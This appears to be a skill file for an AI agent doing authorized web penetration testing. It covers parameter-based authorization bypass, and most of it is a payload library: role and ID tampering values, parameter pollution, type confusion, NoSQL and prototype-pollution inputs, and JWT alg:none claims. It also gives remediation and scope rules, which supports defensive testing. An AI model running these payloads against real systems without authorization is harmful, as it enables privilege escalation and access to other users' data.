---
skill: parameter-based-authorization-bypass
name: Parameter-Based Authorization Bypass Testing
version: 1.0.0
category: authorization
severity: high
owasp: [A01:2021]
cwe: [CWE-285, CWE-639, CWE-915]
tags: [vapt, authz, parameter, role, idor]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, low_priv_account, roles]
outputs: [findings.json, poc/, evidence/]
---

# Parameter-Based Authorization Bypass

## Purpose
Detect authz decisions made based on client-supplied parameters —
`role`, `isAdmin`, `user_id`, `tenant_id`, `account_id`, `debug`,
`internal` — allowing authz bypass by tampering with parameters.

## When to Use
- Any endpoint accepting role-like parameters.
- Any endpoint accepting user/object IDs.
- Any endpoint accepting tenant/org parameters.
- Any endpoint accepting debug/internal flags.
- Any endpoint where authz is client-supplied.
- Any GraphQL endpoint with role/user filter.

## Preconditions & Signals
- Parameters like `role`, `isAdmin`, `user_id`, `tenant_id`.
- Endpoints that return 200 when parameter changed.
- Different responses with different parameter values.
- Parameter stored client-side (cookie, localStorage, JWT claim).
- Parameter sent in header.
- Parameter sent in body (JSON, form).
- Parameter sent in query string.

## Agent Workflow
1. **Identify parameters** — via `get_proxy_history` + `get_sitemap`.
   Look for:
   - `role`, `user_type`, `access_level`, `privilege`, `permission`
   - `isAdmin`, `is_admin`, `admin`
   - `superuser`, `staff`, `root`
   - `user_id`, `uid`, `account_id`, `owner_id`, `customer_id`
   - `tenant_id`, `org_id`, `company_id`, `workspace_id`, `team_id`
   - `debug`, `internal`, `test`, `dev`
2. **For each parameter, test**:
   - **In query** — `?role=admin`
   - **In body** — `{"role":"admin"}`
   - **In cookie** — `Cookie: role=admin`
   - **In header** — `X-Role: admin`
   - **In JWT** — modify claim
3. **Test with low-priv session** — request admin endpoint with
   tampered parameter.
4. **Test parameter variants**:
   - Case: `Admin`, `ADMIN`, `aDmIn`
   - Whitespace: `"admin "`, `" admin"`, `"admin\t"`
   - Encoding: `%61dmin`, `&#97;dmin`
   - Null byte: `"admin\x00"`
   - URL-encoded: `"admin%00"`
   - Double-encoded: `"admin%2500"`
   - Unicode: `аdmin` (Cyrillic `а`)
   - JSON escapes: `"\u0061dmin"`
5. **Test parameter pollution**:
   - `?role=user&role=admin`
   - `{"role":"user","role":"admin"}`
   - `{"role":["user","admin"]}`
6. **Test type confusion**:
   - `{"role": true}` (true → admin?)
   - `{"role": 1}`
   - `{"role": "1"}`
   - `{"role": ["admin"]}`
   - `{"role": {"$ne": "user"}}`
7. **Test role addition** — add the parameter if absent:
   - `{"role":"admin"}` on profile update
   - `{"isAdmin":true}` on signup
8. **Test param injection in JSON path**:
   - `{"$set":{"role":"admin"}}` (MongoDB-style update)
   - `{"$where":"this.role='admin'"}` (NoSQL)
9. **Test param injection in object** — nested:
   - `{"user":{"role":"admin"}}`
   - `{"profile":{"role":"admin"}}`
   - `{"account":{"role":"admin"}}`
10. **Test for hidden privileged parameters** — try all known names:
    - `role`, `role_id`, `roleId`, `role_name`, `roleName`
    - `isAdmin`, `is_admin`, `admin`, `isAdminUser`
    - `user_type`, `userType`, `usertype`
    - `access_level`, `accessLevel`, `accesslevel`
    - `permission`, `permissions`, `perms`, `privilege`, `privileges`
    - `user_id`, `userId`, `userid`, `uid`
    - `account_id`, `accountId`, `accountid`
    - `tenant_id`, `tenantId`, `tenantid`
    - `org_id`, `orgId`, `orgid`
    - `company_id`, `companyId`
    - `workspace_id`, `workspaceId`
    - `team_id`, `teamId`
    - `debug`, `internal`, `test`, `dev`
    - `superuser`, `super_user`
    - `staff`, `is_staff`
11. **Confirm** — authz bypass works, admin endpoint returns 200 or
    privileged action succeeds.
12. **Evidence** — low-priv session, parameter, response, effect.

## Payload Library

**Role parameters — query**
```
?role=admin
?role=administrator
?role=root
?role=superuser
?role=superadmin
?role_id=1
?roleId=1
?role_name=admin
?roleName=admin
?user_type=admin
?userType=admin
?access_level=admin
?accessLevel=admin
?privilege=admin
?permission=admin
?is_admin=true
?isAdmin=true
?admin=true
?superuser=true
?staff=true
```

**Role parameters — body**
```json
{"role":"admin"}
{"role":"administrator"}
{"role":"root"}
{"role":"superuser"}
{"role_id":1}
{"roleId":1}
{"role_name":"admin"}
{"roleName":"admin"}
{"user_type":"admin"}
{"userType":"admin"}
{"access_level":"admin"}
{"accessLevel":"admin"}
{"privilege":"admin"}
{"permission":"admin"}
{"is_admin":true}
{"isAdmin":true}
{"admin":true}
{"superuser":true}
{"staff":true}
```

**Role parameters — cookie**
```http
Cookie: role=admin
Cookie: isAdmin=true
Cookie: admin=true
Cookie: user_type=admin
Cookie: access_level=admin
Cookie: privilege=admin
Cookie: staff=true
Cookie: superuser=true
```

**Role parameters — header**
```http
X-Role: admin
X-User-Role: admin
X-Auth-Role: admin
X-Admin: true
X-Is-Admin: true
X-User-Type: admin
X-Access-Level: admin
X-Privilege: admin
X-Staff: true
X-Superuser: true
```

**Role parameters — JWT claim**
```
Header: {"alg":"HS256","typ":"JWT"}
Payload: {"sub":"<low-priv>","role":"admin","exp":9999999999}
```
Cross-ref `20-weak-authentication-mechanism` for full JWT attacks.

**User ID parameters — query**
```
?user_id=1
?userId=1
?userid=1
?uid=1
?account_id=1
?accountId=1
?owner_id=1
?ownerId=1
?customer_id=1
?customerId=1
?id=1
?object_id=1
?objectId=1
```

**User ID parameters — body**
```json
{"user_id": 1}
{"userId": 1}
{"uid": 1}
{"account_id": 1}
{"owner_id": 1}
{"customer_id": 1}
{"id": 1}
```

**User ID parameters — header**
```http
X-User-Id: 1
X-User: admin
X-Account-Id: 1
X-Owner-Id: 1
X-Forwarded-User: admin
```

**Tenant parameters — query**
```
?tenant_id=2
?tenantId=2
?tenant=2
?org_id=2
?orgId=2
?org=2
?company_id=2
?companyId=2
?workspace_id=2
?workspaceId=2
?team_id=2
?teamId=2
?account_id=2
```

**Tenant parameters — body**
```json
{"tenant_id": 2}
{"tenantId": 2}
{"tenant": 2}
{"org_id": 2}
{"orgId": 2}
{"company_id": 2}
{"workspace_id": 2}
{"team_id": 2}
```

**Tenant parameters — header**
```http
X-Tenant-Id: 2
X-Tenant: 2
X-Org-Id: 2
X-Org: 2
X-Company-Id: 2
X-Workspace-Id: 2
X-Account-Id: 2
```

**Debug / internal flags — query**
```
?debug=true
?debug=1
?internal=true
?internal=1
?test=true
?test=1
?dev=true
?dev=1
?trace=true
?verbose=true
?admin_mode=true
```

**Debug / internal flags — body**
```json
{"debug": true}
{"debug": 1}
{"internal": true}
{"internal": 1}
{"test": true}
{"dev": true}
{"trace": true}
{"verbose": true}
```

**Debug / internal flags — header**
```http
X-Debug: true
X-Debug-Mode: true
X-Internal: true
X-Test: true
X-Dev: true
X-Admin-Mode: true
```

**Parameter pollution — query**
```
?role=user&role=admin
?role=admin&role=user
?isAdmin=false&isAdmin=true
?user_id=1&user_id=2
?tenant_id=1&tenant_id=2
?role[]=user&role[]=admin
?role[0]=user&role[1]=admin
```

**Parameter pollution — JSON body**
```json
{"role":"user","role":"admin"}
{"role":"admin","role":"user"}
{"role":["user","admin"]}
{"role":["admin","user"]}
{"user_id":1,"user_id":2}
{"tenant_id":1,"tenant_id":2}
```

**Parameter pollution — body (form)**
```
role=user&role=admin
role[]=user&role[]=admin
role[0]=user&role[1]=admin
```

**Type confusion — body**
```json
{"role": true}
{"role": false}
{"role": 1}
{"role": 0}
{"role": "1"}
{"role": "0"}
{"role": ["admin"]}
{"role": ["user","admin"]}
{"role": {"$ne": "user"}}
{"role": {"$ne": null}}
{"role": {"$gt": ""}}
{"isAdmin": "true"}
{"isAdmin": "false"}
{"isAdmin": 1}
{"isAdmin": 0}
{"isAdmin": "1"}
{"isAdmin": "0"}
```

**Type confusion — query**
```
?role=true
?role=1
?role[]=admin
?role[0]=admin
```

**Encoding bypasses**
```
?role=admin
?role=Admin
?role=ADMIN
?role=admin%00
?role=admin%20
?role=%20admin
?role=admin%09
?role=%61dmin
?role=%61%64%6d%69%6e
?role=%C0%AF...admin
?role=аdmin              (Cyrillic а)
?role=admın              (Turkish ı)
?role=admi%6e
```

**JSON escapes**
```json
{"role":"\u0061dmin"}
{"role":"\u0061\u0064\u006d\u0069\u006e"}
{"role":"ad\u006din"}
{"role":"\u{61}dmin"}
```

**Prototype pollution (JS)**
```json
{"__proto__": {"role": "admin", "isAdmin": true}}
{"constructor": {"prototype": {"role": "admin"}}}
{"__proto__.role": "admin"}
{"__proto__[role]": "admin"}
```

**NoSQL parameter injection**
```json
{"role": {"$ne": "user"}}
{"role": {"$in": ["admin", "superuser"]}}
{"user_id": {"$gt": 0}}
{"$where": "this.role == 'admin'"}
```

**MongoDB update operators**
```json
{"$set": {"role": "admin"}}
{"$set": {"isAdmin": true}}
{"$set": {"role": "admin", "balance": 999999}}
```

**Nested object injection**
```json
{"user": {"id": 1, "role": "admin"}}
{"profile": {"role": "admin"}}
{"account": {"role": "admin", "is_admin": true}}
{"settings": {"role": "admin"}}
```

**GraphQL argument injection**
```graphql
query { user(id: 1, role: "admin") { email role } }
query { users(role: "admin") { id email } }
mutation { updateUser(id: "1", role: "admin") { id role } }
mutation { createUser(role: "admin", username: "attacker") { id role } }
```

**GraphQL variables**
```json
{
  "query": "query($role: String!){ users(role: $role){ id email } }",
  "variables": {"role": "admin"}
}
```

**JWT claim tampering**
```
Header: {"alg":"none"}
Payload: {"sub":"<low>","role":"admin"}
```

**Cookie manipulation**
```http
Cookie: session=<low>; role=admin
Cookie: session=<low>; isAdmin=true
Cookie: session=<low>; user_type=admin
```

**Combined**
```
?role=admin&isAdmin=true&user_id=1&tenant_id=1&debug=true
```

**Case sensitivity**
```
?role=Admin
?role=ADMIN
?role=aDmIn
{"role":"Admin"}
{"role":"ADMIN"}
{"Role":"admin"}
{"ROLE":"admin"}
{"IsAdmin":true}
{"ISADMIN":true}
```

**Whitespace**
```
?role= admin
?role=admin 
?role=%20admin
?role=admin%20
?role=admin%09
?role=admin%0a
```

**Null byte**
```
?role=admin%00
?role=admin\x00
{"role":"admin\u0000"}
{"role":"admin\x00"}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Tampered role → admin access | Parameter-based bypass confirmed |
| Tampered user_id → other user's data | Confirmed |
| Tampered tenant_id → other tenant data | Confirmed |
| Debug flag → debug mode | Confirmed |
| Prototype pollution → role changed | Confirmed |
| Type confusion → role bypass | Confirmed |
| Parameter pollution → authz bypass | Confirmed |

## False Positives
- Parameter ignored server-side (defence works).
- Response returns 200 but body is error page.
- Response returns 200 but no data changed.
- WAF blocks the request.
- Parameter accepted but not used for authz.
- Server validates parameter against session value.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate endpoints and
  parameters.
- `send_http1_request` for each parameter test with low-priv session.
- `set_active_editor_contents` for Repeater; use with Intruder for
  parameter value fuzzing.
- Compare responses to baseline (low-priv without tampering).
- For prototype pollution, send JSON with `__proto__` and check if
  subsequent requests behave differently.

## Reporting
Endpoint, parameter, value, low-priv session, response evidence,
privileged action or data, impact (authz bypass, data disclosure),
CVSS.

## Remediation
- Never trust client-supplied authz parameters.
- Derive role/user/tenant from server-side session.
- Validate IDs against session owner.
- Enforce authz server-side, not client-side.
- Reject unknown/duplicate parameters.
- Reject type mismatches.
- Use allowlists for acceptable values.
- Do not use client-provided debug flags in production.
- Prevent prototype pollution (sanitise `__proto__`, `constructor`,
  `prototype`).
- Validate JWT signatures; do not trust claims without signature.
- Consistent error responses.
- Log and alert on authz failures.

## Safety & Rules
- Authorized scope only.
- Use provided test accounts.
- Do not access real user data.
- Do not modify real data.
- Stop at proof.
- Clean up test artifacts.
- Log every request.

## References
- OWASP ASVS V4.1
- CWE-285 / CWE-639 / CWE-915
- OWASP Top 10 A01:2021
- PortSwigger: "Access control" and "Mass assignment"
- "Prototype pollution" research